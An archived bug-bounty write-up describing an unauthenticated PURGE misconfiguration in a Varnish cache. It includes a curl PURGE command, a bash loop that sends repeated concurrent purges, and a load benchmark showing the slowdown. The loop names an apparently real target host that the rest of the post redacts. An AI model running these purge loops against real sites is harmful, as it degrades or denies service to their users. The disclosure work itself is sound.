# Unauthenticated PURGE on Varnish | My First Valid Bug

- **Source URL:** https://medium.com/@cx780496/unauthenticated-purge-on-varnish-my-first-valid-bug-62a359ad711b?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905183254/https://medium.com/@cx780496/unauthenticated-purge-on-varnish-my-first-valid-bug-62a359ad711b?source=rss------bug_bounty-5
- **Fetched:** 2026-12-15
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10080 (id 10080)
- **Method:** trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Unauthenticated PURGE on Varnish | My First Valid Bug

بسم الله والصلاة والسلام على نبينا المجاهد الشهيد

Hello everyone! I am really happy to announce that I got my first valid bug from a VDP Program let say it’s name is redacted.com, so let us navigate through the intricacies of this discovery.

first what is Varnish Cache, **Varnish Cache** is a high-performance HTTP reverse proxy and caching solution designed to accelerate web applications. It's commonly placed between users and the backend server to **store (cache)** copies of web pages and static assets, so that repeated requests can be served **much faster** without hitting the origin server every time.

### 📌 Summary

During a routine security scan as part of a Vulnerability Disclosure Program (VDP), I identified a misconfiguration in the Varnish caching layer on this subdomain `academy.redacted.com` This misconfiguration allowed **unauthenticated users** to send `PURGE` requests to the server, resulting in a full cache eviction.

While it may seem minor at first glance, this issue introduces a range of potential risks — from degraded user experience to backend resource exhaustion, and even application-level denial of service (DoS)

### Proof of Concept (PoC)

first I Purge the homepage cache

`curl -X PURGE https://academy.redacted.com`
*the server whispers back*

```
{
    "status": "ok",
    "id": "XXXXX"
}
```
🎉 **Success!** 🎉

but how we can prove the impact of this Misconfiguration🤔 ?

1. first I make a simple bash script to Purge homepage cache repeatedly

```
for i in {1..50}; do
  curl -s -X PURGE https://academy.usz.ch/ > /dev/null &
done
wait
```
2\. Measure the performance impact

`ab -n 100 -c 10 https://academy.redacted.com/`
### Benchmark Results (After Purging):

- **Requests per second:** 15.24 req/sec
- **Mean time per request:** 655 ms
- **99% of requests** exceeded **3 seconds**
- **Transfer rate:** 30.41 Kbytes/sec

These results clearly show that requests were no longer being served from cache, and the backend was fully handling each response, leading to significant performance degradation.

### 🎯 Impact

- **Backend Load Increase:** Each purge forces the application to regenerate and serve full responses from origin, increasing CPU, memory, and DB usage.
- **Latency:** Degraded response times impact all users, especially during high traffic periods.
- **Scalability Limitations:** Attackers can exploit this to repeatedly clear the cache and overload backend resources.
- **Denial of Service (DoS):** Automated purge loops can lead to service unavailability.
- **Increased Infrastructure Costs:** Higher backend usage may result in increased cloud or CDN bills.

Thanks for reading.
